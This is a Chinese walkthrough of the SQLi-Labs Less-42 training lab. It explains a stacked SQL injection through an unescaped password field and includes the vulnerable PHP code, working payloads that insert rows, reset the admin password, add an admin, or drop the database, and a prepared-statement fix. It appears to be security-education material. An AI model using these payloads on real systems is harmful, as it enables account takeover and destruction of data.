# SQLi-Labs Less-42 登录框堆叠注入 通关笔记

> 前面堆叠注入都在 URL 参数里。
>
> **L42 在登录框的"密码"字段——用户名被转义了，密码没有。**

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-42 (POST - Stacked Query) |
| 地址 | `http://localhost/sqli-labs/Less-42/` |
| 传参 | POST（`login_user` / `login_password`） |
| 注入点 | **`login_password`** |
| 能力 | 堆叠查询（可增删改） |

---

## 二、后台代码（`login.php`）

```php
$username = mysqli_real_escape_string($con1, $_POST["login_user"]);   // 转义了
$password = $_POST["login_password"];                                  // ★ 没转义

$sql = "SELECT * FROM users WHERE username='$username' and password='$password'";

if (@mysqli_multi_query($con1, $sql)) { ... }
print_r(mysqli_error($con1));
```

### 2.1 两个参数待遇不同

| 参数 | 处理 | 能注入吗 |
| --- | --- | --- |
| `login_user` | `mysqli_real_escape_string` | ❌ |
| `login_password` | **原样** | ✅ |

**这和 L17 是同一个套路：只防一个，漏了另一个。**

### 2.2 为什么用户名要填 admin

**因为 `mysqli_multi_query` 之后还要 `mysqli_store_result()` 判断。**

**用户名填个真实存在的（`admin`），流程才走得下去。**

---

## 三、我的解题步骤

### 步骤 1：确认注入点

**用户名填 `admin`，密码填 `1'`：**

```
login_user=admin
login_password=1'
```

**页面报错（能看到 SQL 语法错误）。**

**说明密码字段没转义。**

### 步骤 2：堆叠插入（安全验证）

```
login_user=admin
login_password=1'; insert into users(id,username,password) values(93,0x733432,0x733432) -- 
```

> `0x733432` = `s42`

**页面：不一定有回显。**

**数据库确认：**

```
id=93, username=s42
```

**我实测确认过。**

### 步骤 3：清理

```sql
delete from security.users where id=93;
```

---

## 四、原理分析

### 4.1 拼出来的 SQL

```
$username = admin
$password = 1'; insert into users(...) -- 
```

```sql
SELECT * FROM users WHERE username='admin' and password='1'; 
INSERT INTO users(id,username,password) VALUES(93,'s42','s42'); -- '
```

**第一条查询 + 第二条插入同时执行。**

### 4.2 更危险的用法（只说，不真做）

**改掉 admin 的密码：**

```
login_password=1'; update users set password='hacked' where username='admin' -- 
```

**加一个管理员：**

```
login_password=1'; insert into users(username,password) values('hacker','123456') -- 
```

**删库：**

```
login_password=1'; drop database security -- 
```

**这些都会真的生效——因为在 `multi_query` 里。**

### 4.3 为什么这是"最危险"的一类

| 类型 | 能力 |
| --- | --- |
| union | 读 |
| 报错 | 读 |
| 盲注 | 读 |
| **堆叠** | **读 + 写 + 删** |

**一个登录框，就能改掉管理员的密码。**

---

## 五、踩坑

### 坑 1：在用户名字段注入

**被转义了，打不通。**

**必须用密码字段。**

### 坑 2：用户名随便填

**填不存在的用户名，第一条查询为空，流程可能提前返回。**

**填 `admin` 最稳。**

### 坑 3：以为没回显就是失败

**堆叠注入不回显。**

**去数据库里看。**

---

## 六、防御

```php
$stmt = $mysqli->prepare("SELECT * FROM users WHERE username=? AND password=?");
$stmt->bind_param('ss', $username, $password);
$stmt->execute();
```

**两个参数都要绑定。**

**外加：数据库账号不给 INSERT/UPDATE/DELETE 权限。**

---

## 七、总结

| 要点 | 内容 |
| --- | --- |
| 注入点 | `login_password` |
| 用户名 | 必须真实（`admin`） |
| 能力 | 堆叠：增删改 |
| 验证 | 查数据库 |

**一句话**：

> **用户名防住了，密码没防——等于没防。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [PHP: mysqli_multi_query](https://www.php.net/manual/zh/mysqli.multi-query.php)
